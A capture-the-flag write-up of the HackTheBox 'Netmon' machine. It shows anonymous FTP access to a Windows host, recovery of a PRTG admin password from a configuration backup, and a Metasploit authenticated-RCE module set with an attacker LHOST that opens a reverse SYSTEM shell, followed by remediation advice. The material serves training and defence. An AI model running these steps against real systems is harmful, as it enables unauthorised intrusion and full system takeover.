# Netmon — HackTheBox Writeup

**Platform:** HackTheBox | **Difficulty:** Easy | **Target IP:** 10.129.153.47 | **Attacker IP:** 10.10.15.130

## Machine info

![Netmon machine card](images/01-machine-card.png)

## Summary

**Netmon** is a HackTheBox machine built around anonymous FTP access to an old PRTG Network Monitor configuration backup whose administrative credential follows a predictable, dated pattern, letting an authenticated Metasploit module execute code directly as SYSTEM.

**Attack chain:** FTP Anonymous Access → PRTG Configuration Credential Disclosure → PRTG Authentication Remote Code Execution → SYSTEM

## 1. Reconnaissance

Reconnaissance began with a TCP port scan.

```
nmap -sS -sV -sC -oN scan.txt 10.129.153.47

PORT     STATE SERVICE      VERSION
21/tcp   open  ftp          Microsoft ftpd
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| 02-02-19  11:18PM                 1024 .rnd
| 02-25-19  09:15PM       <DIR>          inetpub
| 07-16-16  08:18AM       <DIR>          PerfLogs
| 02-25-19  09:56PM       <DIR>          Program Files
| 02-02-19  11:28PM       <DIR>          Program Files (x86)
| 02-03-19  07:08AM       <DIR>          Users
|_11-10-23  09:20AM       <DIR>          Windows
| ftp-syst: 
|_  SYST: Windows_NT
80/tcp   open  http         Indy httpd 18.1.37.13946 (Paessler PRTG bandwidth monitor)
|_http-server-header: PRTG/18.1.37.13946
|_http-title: Did not follow redirect to /index.htm
135/tcp  open  msrpc        Microsoft Windows RPC
139/tcp  open  netbios-ssn  Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds Microsoft Windows Server 2008 R2 - 2012 microsoft-ds
5985/tcp open  http         Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
Service Info: OSs: Windows, Windows Server 2008 R2 - 2012; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required
| smb-security-mode: 
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
|_clock-skew: mean: -5s, deviation: 0s, median: -5s
| smb2-time: 
|   date: 2026-12-18T19:45:38
|_  start_date: 2026-12-18T19:42:18
```

The scan found anonymous FTP access enabled on the target, a Windows host also running Paessler `PRTG Network Monitor` on port 80.

Browsing to port 80 confirmed the PRTG web login page.

![PRTG Network Monitor login page](images/02-prtg-login-page.png)

## 2. FTP Anonymous Access

The FTP service accepted anonymous credentials:

```
ftp 10.129.153.47
Connected to 10.129.153.47.
220 Microsoft FTP Service
Name (10.129.153.47:kaskamilla): Anonymous
331 Anonymous access allowed, send identity (e-mail name) as password.
Password: 
230 User logged in.
Remote system type is Windows_NT.
```

Listing the root directory revealed the contents of the `C:\` drive:

```
ftp> ls

02-02-19  11:18PM                 1024 .rnd
02-25-19  09:15PM       <DIR>          inetpub
07-16-16  08:18AM       <DIR>          PerfLogs
02-25-19  09:56PM       <DIR>          Program Files
02-02-19  11:28PM       <DIR>          Program Files (x86)
02-03-19  07:08AM       <DIR>          Users
11-10-23  09:20AM       <DIR>          Windows
226 Transfer complete.
```

## 3. Credential Disclosure via PRTG Configuration Backup

Navigating into the hidden `ProgramData` directory revealed a `Paessler\PRTG Network Monitor` folder containing the application's configuration files:

```
ftp> ls

12-18-26  02:52PM       <DIR>          Configuration Auto-Backups
12-18-26  02:52PM       <DIR>          Log Database
02-02-19  11:18PM       <DIR>          Logs (Debug)
02-02-19  11:18PM       <DIR>          Logs (Sensors)
02-02-19  11:18PM       <DIR>          Logs (System)
12-18-26  02:52PM       <DIR>          Logs (Web Server)
12-18-26  02:52PM       <DIR>          Monitoring Database
02-25-19  09:54PM              1189697 PRTG Configuration.dat
02-25-19  09:54PM              1189697 PRTG Configuration.old
07-14-18  02:13AM              1153755 PRTG Configuration.old.bak
12-18-26  02:52PM              1641474 PRTG Graph Data Cache.dat
02-25-19  10:00PM       <DIR>          Report PDFs
02-02-19  11:18PM       <DIR>          System Information Database
02-02-19  11:40PM       <DIR>          Ticket Database
02-02-19  11:18PM       <DIR>          ToDo Database
226 Transfer complete.
```

The configuration files and backups were downloaded for offline inspection:

```
ftp> mget *
mget PRTG Configuration.dat [anpqy?]? y
226 Transfer complete.
1189697 bytes received in 00:00 (1.14 MiB/s)
mget PRTG Configuration.old [anpqy?]? y
226 Transfer complete.
1189697 bytes received in 00:00 (1.14 MiB/s)
mget PRTG Configuration.old.bak [anpqy?]? y
226 Transfer complete.
1153755 bytes received in 00:00 (1.16 MiB/s)
mget PRTG Graph Data Cache.dat [anpqy?]? y
226 Transfer complete.
1641474 bytes received in 00:01 (1.28 MiB/s)
```

A direct grep for `password` in `PRTG Configuration.old.bak` matched only empty XML tags. Widening the grep context revealed the stored credential further down the file:

```
cat PRTG\ Configuration.old.bak | grep -A5 "password"

<dbpassword>
  <!-- User: prtgadmin -->
  PrTg@dmin2018
```

This credential did not authenticate against the PRTG web login.

The backup significantly predated the current configuration files. The recovered password embedded its creation year, suggesting the administrative credential followed a yearly pattern. Substituting the current year produced a working credential that authenticated successfully:

![PRTG login submitted with the recovered credential](images/03-login-success.png)

![PRTG dashboard after authentication](images/04-dashboard.png)

## 4. Remote Code Execution via PRTG Authentication

With a valid administrative credential confirmed, the `prtg_authenticated_rce` module was selected and configured against the target:

```
msf > use exploit/windows/http/prtg_authenticated_rce
msf exploit(windows/http/prtg_authenticated_rce) > set ADMIN_PASSWORD PrTg@dmin2019
msf exploit(windows/http/prtg_authenticated_rce) > set rhosts 10.129.153.47
msf exploit(windows/http/prtg_authenticated_rce) > set lhost 10.10.15.130
```

The exploit was launched, successfully authenticating and opening a Meterpreter session:

![Meterpreter session opened via PRTG Authenticated RCE](images/05-meterpreter-session.png)

SYSTEM privileges were confirmed directly:

```
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

A native shell was then obtained:

```
meterpreter > shell
Process 908 created.
Channel 1 created.
Microsoft Windows [Version 10.0.14393]
(c) 2016 Microsoft Corporation. All rights reserved.

C:\Windows\system32>
```

Both target files were present directly on the desktops of `Public` and `Administrator`:

![User target file](images/06-user-flag.png)

![Root target file](images/07-root-flag.png)

## Root Cause & Remediation

| Issue | Fix |
|---|---|
| Anonymous FTP access exposed the entire `C:\` drive, including a `PRTG Configuration.old.bak` backup holding the `prtgadmin` account's credential in a predictable, dated format | Disable anonymous FTP access and avoid retaining plaintext credentials in configuration backups |
| The authenticated `PRTG Network Monitor` web interface allowed arbitrary command execution through its notification feature, reachable with the recovered administrative credential | Restrict notification and execute-program sensors to trusted administrators and enforce strong, rotated credentials for the administrative account |
